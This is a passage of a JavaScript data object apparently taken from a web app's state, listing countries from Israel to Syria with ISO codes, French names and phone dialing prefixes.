                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSUz_",
                                code: "IL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Isra\u00EBl",
                                },
                                phoneCodePrefix: "972",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSVT_",
                                code: "IT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Italie",
                                },
                                phoneCodePrefix: "39",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSk3_",
                                code: "JM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Jama\u00EFque",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSlD_",
                                code: "JP",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Japon",
                                },
                                phoneCodePrefix: "81",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSkX_",
                                code: "JE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Jersey",
                                },
                                phoneCodePrefix: "44",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSk__",
                                code: "JO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Jordanie",
                                },
                                phoneCodePrefix: "962",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS1r_",
                                code: "KZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Kazakhstan",
                                },
                                phoneCodePrefix: "7",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS0X_",
                                code: "KE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Kenya",
                                },
                                phoneCodePrefix: "254",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS0f_",
                                code: "KG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Kirghizstan",
                                },
                                phoneCodePrefix: "996",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS0n_",
                                code: "KI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Kiribati",
                                },
                                phoneCodePrefix: "686",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViWEv_",
                                code: "XK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Kosovo",
                                },
                                phoneCodePrefix: "383",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS1f_",
                                code: "KW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Kowe\u00EFt",
                                },
                                phoneCodePrefix: "965",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTEH_",
                                code: "LA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Laos",
                                },
                                phoneCodePrefix: "856",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUkX_",
                                code: "RE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "La\x20R\u00E9union",
                                },
                                phoneCodePrefix: "262",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTFP_",
                                code: "LS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Lesotho",
                                },
                                phoneCodePrefix: "266",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTFb_",
                                code: "LV",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Lettonie",
                                },
                                phoneCodePrefix: "371",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTEL_",
                                code: "LB",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Liban",
                                },
                                phoneCodePrefix: "961",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTFL_",
                                code: "LR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Liberia",
                                },
                                phoneCodePrefix: "231",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTFn_",
                                code: "LY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Libye",
                                },
                                phoneCodePrefix: "218",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTEn_",
                                code: "LI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Liechtenstein",
                                },
                                phoneCodePrefix: "423",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTFT_",
                                code: "LT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Lituanie",
                                },
                                phoneCodePrefix: "370",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTFX_",
                                code: "LU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Luxembourg",
                                },
                                phoneCodePrefix: "352",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUv_",
                                code: "MK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mac\u00E9doine\x20du\x20Nord",
                                },
                                phoneCodePrefix: "389",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUf_",
                                code: "MG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Madagascar",
                                },
                                phoneCodePrefix: "261",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVn_",
                                code: "MY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Malaisie",
                                },
                                phoneCodePrefix: "60",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVf_",
                                code: "MW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Malawi",
                                },
                                phoneCodePrefix: "265",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVb_",
                                code: "MV",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Maldives",
                                },
                                phoneCodePrefix: "960",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUz_",
                                code: "ML",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mali",
                                },
                                phoneCodePrefix: "223",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVT_",
                                code: "MT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Malte",
                                },
                                phoneCodePrefix: "356",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUH_",
                                code: "MA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Maroc",
                                },
                                phoneCodePrefix: "212",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVH_",
                                code: "MQ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Martinique",
                                },
                                phoneCodePrefix: "596",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVX_",
                                code: "MU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Maurice",
                                },
                                phoneCodePrefix: "230",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVL_",
                                code: "MR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mauritanie",
                                },
                                phoneCodePrefix: "222",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViWVT_",
                                code: "YT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mayotte",
                                },
                                phoneCodePrefix: "262",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVj_",
                                code: "MX",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mexique",
                                },
                                phoneCodePrefix: "52",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRk3_",
                                code: "FM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Micron\u00E9sie",
                                },
                                phoneCodePrefix: "691",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUT_",
                                code: "MD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Moldavie",
                                },
                                phoneCodePrefix: "373",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUP_",
                                code: "MC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Monaco",
                                },
                                phoneCodePrefix: "377",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTU7_",
                                code: "MN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mongolie",
                                },
                                phoneCodePrefix: "976",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUX_",
                                code: "ME",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mont\u00E9n\u00E9gro",
                                },
                                phoneCodePrefix: "382",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVP_",
                                code: "MS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Montserrat",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTVr_",
                                code: "MZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Mozambique",
                                },
                                phoneCodePrefix: "258",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTU3_",
                                code: "MM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Myanmar\x20\x28Birmanie\x29",
                                },
                                phoneCodePrefix: "95",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkH_",
                                code: "NA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Namibie",
                                },
                                phoneCodePrefix: "264",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTlL_",
                                code: "NR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Nauru",
                                },
                                phoneCodePrefix: "674",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTlD_",
                                code: "NP",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "N\u00E9pal",
                                },
                                phoneCodePrefix: "977",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkn_",
                                code: "NI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Nicaragua",
                                },
                                phoneCodePrefix: "505",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkX_",
                                code: "NE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Niger",
                                },
                                phoneCodePrefix: "227",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkf_",
                                code: "NG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Nigeria",
                                },
                                phoneCodePrefix: "234",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTlX_",
                                code: "NU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Niue",
                                },
                                phoneCodePrefix: "683",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTk__",
                                code: "NO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Norv\u00E8ge",
                                },
                                phoneCodePrefix: "47",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkP_",
                                code: "NC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Nouvelle-Cal\u00E9donie",
                                },
                                phoneCodePrefix: "687",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTlr_",
                                code: "NZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Nouvelle-Z\u00E9lande",
                                },
                                phoneCodePrefix: "64",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViT03_",
                                code: "OM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Oman",
                                },
                                phoneCodePrefix: "968",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVUf_",
                                code: "UG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Ouganda",
                                },
                                phoneCodePrefix: "256",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVVr_",
                                code: "UZ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Ouzb\u00E9kistan",
                                },
                                phoneCodePrefix: "998",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEv_",
                                code: "PK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Pakistan",
                                },
                                phoneCodePrefix: "92",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUFf_",
                                code: "PW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Palaos",
                                },
                                phoneCodePrefix: "680",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEH_",
                                code: "PA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Panama",
                                },
                                phoneCodePrefix: "507",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEf_",
                                code: "PG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Papouasie-Nouvelle-Guin\u00E9e",
                                },
                                phoneCodePrefix: "675",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUFn_",
                                code: "PY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Paraguay",
                                },
                                phoneCodePrefix: "595",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTkz_",
                                code: "NL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Pays-Bas",
                                },
                                phoneCodePrefix: "31",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQlH_",
                                code: "BQ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Pays-Bas\x20carib\u00E9ens",
                                },
                                phoneCodePrefix: "599",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEX_",
                                code: "PE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "P\u00E9rou",
                                },
                                phoneCodePrefix: "51",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEj_",
                                code: "PH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Philippines",
                                },
                                phoneCodePrefix: "63",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEz_",
                                code: "PL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Pologne",
                                },
                                phoneCodePrefix: "48",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUEb_",
                                code: "PF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Polyn\u00E9sie\x20fran\u00E7aise",
                                },
                                phoneCodePrefix: "689",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUFL_",
                                code: "PR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Porto\x20Rico",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUFT_",
                                code: "PT",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Portugal",
                                },
                                phoneCodePrefix: "351",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUUH_",
                                code: "QA",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Qatar",
                                },
                                phoneCodePrefix: "974",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViSEv_",
                                code: "HK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "R.A.S.\x20chinoise\x20de\x20Hong\x20Kong",
                                },
                                phoneCodePrefix: "852",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTU__",
                                code: "MO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "R.A.S.\x20chinoise\x20de\x20Macao",
                                },
                                phoneCodePrefix: "853",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0b_",
                                code: "CF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "R\u00E9publique\x20centrafricaine",
                                },
                                phoneCodePrefix: "236",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRE__",
                                code: "DO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "R\u00E9publique\x20dominicaine",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUk__",
                                code: "RO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Roumanie",
                                },
                                phoneCodePrefix: "40",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViR0L_",
                                code: "GB",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Royaume-Uni",
                                },
                                phoneCodePrefix: "44",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUlX_",
                                code: "RU",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Russie",
                                },
                                phoneCodePrefix: "7",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUlf_",
                                code: "RW",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Rwanda",
                                },
                                phoneCodePrefix: "250",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViRUj_",
                                code: "EH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Sahara\x20occidental",
                                },
                                phoneCodePrefix: "212",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQkz_",
                                code: "BL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Saint-Barth\u00E9lemy",
                                },
                                phoneCodePrefix: "590",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViS07_",
                                code: "KN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Saint-Christophe-et-Ni\u00E9v\u00E8s",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0j_",
                                code: "SH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Sainte-H\u00E9l\u00E8ne",
                                },
                                phoneCodePrefix: "290",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTEP_",
                                code: "LC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Sainte-Lucie",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU03_",
                                code: "SM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Saint-Marin",
                                },
                                phoneCodePrefix: "378",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTUb_",
                                code: "MF",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Saint-Martin",
                                },
                                phoneCodePrefix: "590",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1j_",
                                code: "SX",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value:
                                    "Saint-Martin\x20\x28partie\x20n\u00E9erlandaise\x29",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUE3_",
                                code: "PM",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Saint-Pierre-et-Miquelon",
                                },
                                phoneCodePrefix: "508",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViVkP_",
                                code: "VC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Saint-Vincent-et-les\x20Grenadines",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1b_",
                                code: "SV",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Salvador",
                                },
                                phoneCodePrefix: "503",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViV1P_",
                                code: "WS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Samoa",
                                },
                                phoneCodePrefix: "685",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQVP_",
                                code: "AS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Samoa\x20am\u00E9ricaines",
                                },
                                phoneCodePrefix: "1",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1T_",
                                code: "ST",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Sao\x20Tom\u00E9-et-Principe",
                                },
                                phoneCodePrefix: "239",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU07_",
                                code: "SN",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "S\u00E9n\u00E9gal",
                                },
                                phoneCodePrefix: "221",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViUlP_",
                                code: "RS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Serbie",
                                },
                                phoneCodePrefix: "381",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0P_",
                                code: "SC",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Seychelles",
                                },
                                phoneCodePrefix: "248",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0z_",
                                code: "SL",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Sierra\x20Leone",
                                },
                                phoneCodePrefix: "232",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0f_",
                                code: "SG",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Singapour",
                                },
                                phoneCodePrefix: "65",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0v_",
                                code: "SK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Slovaquie",
                                },
                                phoneCodePrefix: "421",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0n_",
                                code: "SI",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Slov\u00E9nie",
                                },
                                phoneCodePrefix: "386",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0__",
                                code: "SO",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Somalie",
                                },
                                phoneCodePrefix: "252",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0T_",
                                code: "SD",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Soudan",
                                },
                                phoneCodePrefix: "249",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1P_",
                                code: "SS",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Soudan\x20du\x20Sud",
                                },
                                phoneCodePrefix: "211",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViTEv_",
                                code: "LK",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Sri\x20Lanka",
                                },
                                phoneCodePrefix: "94",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0X_",
                                code: "SE",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Su\u00E8de",
                                },
                                phoneCodePrefix: "46",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViQ0j_",
                                code: "CH",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Suisse",
                                },
                                phoneCodePrefix: "41",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1L_",
                                code: "SR",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Suriname",
                                },
                                phoneCodePrefix: "597",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU0r_",
                                code: "SJ",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Svalbard\x20et\x20Jan\x20Mayen",
                                },
                                phoneCodePrefix: "47",
                              },
                              {
                                __typename: "ConsumerCountry",
                                _id: "gm9Db25zdW1lckNvdW50cnm_ZGNvZGViU1n_",
                                code: "SY",
                                name: {
                                  __typename: "OctoberSkyCountryName",
                                  value: "Syrie",
                                },
                                phoneCodePrefix: "963",
                              },
                              {
                                __typename: "ConsumerCountry",
